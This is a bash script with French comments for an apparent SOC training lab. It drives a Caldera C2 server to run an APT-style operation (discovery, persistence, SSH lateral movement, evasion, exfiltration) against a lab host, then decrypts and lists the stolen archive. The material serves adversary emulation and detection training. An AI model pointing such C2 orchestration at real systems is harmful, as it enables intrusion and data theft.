#!/usr/bin/env bash
# Lance l'opération d'exfiltration APT via l'API REST de Caldera, puis affiche
# l'état et les données reçues côté serveur C2.
#
# À exécuter depuis la racine du dépôt sur l'hôte Containerlab (accès au
# serveur C2 via son adresse de gestion, ou via le réseau du labo).
#
#   ./scripts/attaque/apt-run.sh
#
# Prérequis : l'agent Sandcat doit déjà tourner sur host4
# (voir scripts/attaque/apt-victim-setup.sh), et le serveur Caldera doit être
# démarré. Nécessite curl et jq.
set -euo pipefail

# --- Configuration ---
# Adresse de gestion du conteneur attaquant (atteignable depuis l'hôte clab).
readonly C2_URL="${C2_URL:-http://172.0.255.53:8888}"
readonly API_KEY="${API_KEY:-ADMIN123}"          # clé d'API « red » par défaut (conf/default.yml)
readonly ADVERSARY_ID="33618d7f-ca6e-490c-87cb-4c767bd11304"
readonly OBJECTIVE_ID="495a9828-cab1-44dd-a0ca-66e58177d8cc"
readonly GROUP="red"
readonly C2_CONTAINER="secres-soc-attacker"
readonly OP_NAME="apt-exfil-$(date +%H%M%S)"

command -v jq >/dev/null || { echo "jq requis" >&2; exit 1; }

api() { curl -s -H "KEY: $API_KEY" -H "Content-Type: application/json" "$@"; }

echo "[1/5] Vérification du serveur C2 ($C2_URL)"
api "$C2_URL/api/v2/health" >/dev/null || { echo "serveur C2 injoignable" >&2; exit 1; }

# Planificateur « atomic » (et non « batch ») : il exécute les capacités UNE
# par balise, en respectant STRICTEMENT l'ordre déclaré du profil (découverte ->
# persistance -> mouvement latéral -> évasion -> collecte -> exfiltration) et en
# attendant la fin de chaque étape avant la suivante. « batch » les poussait
# toutes d'un coup : l'exfiltration (curl quasi instantané) se terminait alors
# AVANT les étapes lentes qui la précèdent (pivot SSH, évasion), et l'isolation
# déclenchée sur l'exfil coupait host4 avant qu'on puisse observer le pivot.
# Avec « atomic », l'exfiltration — donc l'isolation — survient bien en dernier.
echo "[2/5] Sélection du planificateur 'atomic' et de la source 'basic'"
planner_id="$(api "$C2_URL/api/v2/planners" | jq -r '.[] | select(.name=="atomic") | .id' | head -n1)"
source_id="$(api "$C2_URL/api/v2/sources"  | jq -r '.[] | select(.name=="basic")  | .id' | head -n1)"
[ -n "$planner_id" ] || { echo "planificateur 'atomic' introuvable" >&2; exit 1; }
echo "    planner=$planner_id source=${source_id:-<aucune>}"

# L'opération ne contacte que les agents « de confiance ». Caldera marque un agent
# non fiable uniquement s'il a cessé d'émettre un hearbeat pendant plus de
# (untrusted_timer + sleep_max), soit ~150 s par défaut ; un agent sain, qui
# emet un hearbeat toutes les 30-60 s, reste donc TOUJOURS fiable. On ne force donc
# PAS la confiance : on se contente de ré-habiliter les agents effectivement
# non fiables (cas typique : un agent interrompu lors d'une session de débogage)
# en l'annonçant explicitement, plutôt que de masquer le décrochage.
echo "[3/6] Vérification de la confiance des agents du groupe '$GROUP'"
untrusted="$(api "$C2_URL/api/v2/agents" \
    | jq -r ".[] | select(.group==\"$GROUP\" and .trusted==false) | .paw")"
if [ -z "$untrusted" ]; then
    echo "    tous les agents '$GROUP' sont déjà fiables (rien à faire)"
else
    for paw in $untrusted; do
        echo "    AVERTISSEMENT : agent $paw non fiable (beacon interrompu > ~150 s)," \
             "ré-habilitation pour relancer l'opération"
        api -X PATCH "$C2_URL/api/v2/agents/$paw" -d '{"trusted":true}' >/dev/null
    done
fi

echo "[4/6] Création et lancement de l'opération '$OP_NAME'"
payload="$(jq -n \
    --arg name "$OP_NAME" --arg adv "$ADVERSARY_ID" --arg grp "$GROUP" \
    --arg plan "$planner_id" --arg src "$source_id" --arg obj "$OBJECTIVE_ID" \
    '{name:$name, adversary:{adversary_id:$adv}, group:$grp,
      planner:{id:$plan}, source:{id:$src}, objective:$obj,
      state:"running", auto_close:true}')"
op_id="$(api -X POST "$C2_URL/api/v2/operations" -d "$payload" | jq -r '.id')"
[ -n "$op_id" ] && [ "$op_id" != "null" ] || { echo "échec de création de l'opération" >&2; exit 1; }
echo "    operation id=$op_id"

echo "[5/6] Attente de la fin de l'opération"
for _ in $(seq 1 60); do
    state="$(api "$C2_URL/api/v2/operations/$op_id" | jq -r '.state')"
    echo "    état : $state"
    case "$state" in finished|cleanup|out_of_time) break ;; esac
    sleep 5
done

echo "[6/6] Données reçues côté serveur C2 (répertoire d'exfiltration /tmp/caldera)"
# Caldera chiffre les fichiers exfiltrés au repos (XOR avec encryption_key).
# On liste l'archive reçue puis on la déchiffre pour prouver son contenu.
docker exec "$C2_CONTAINER" sh -c \
    'find /tmp/caldera -type f 2>/dev/null | xargs -r ls -l' \
    || echo "    (aucune donnée trouvée ou conteneur $C2_CONTAINER absent)"

echo
echo "    Déchiffrement et contenu de la dernière archive reçue :"
docker exec "$C2_CONTAINER" sh -c '
    cd /usr/src/app || exit 0
    F=$(find /tmp/caldera -name "loot.tar.gz" | sort | tail -n1)
    [ -n "$F" ] || { echo "    (aucune archive loot.tar.gz)"; exit 0; }
    python3 - "$F" <<PY
import sys, os
from app.utility.base_world import BaseWorld
import yaml
BaseWorld.apply_config("main", yaml.safe_load(open("conf/default.yml")))
from app.utility.file_decryptor import decrypt
out = "/tmp/loot_clair.tar.gz"
decrypt(sys.argv[1], BaseWorld.get_config(), output_file=out)
os.system("tar tzf %s | sed \"s/^/        /\"" % out)
PY' || echo "    (déchiffrement impossible)"

echo "Terminé. Détail complet dans l'interface Caldera : $C2_URL"
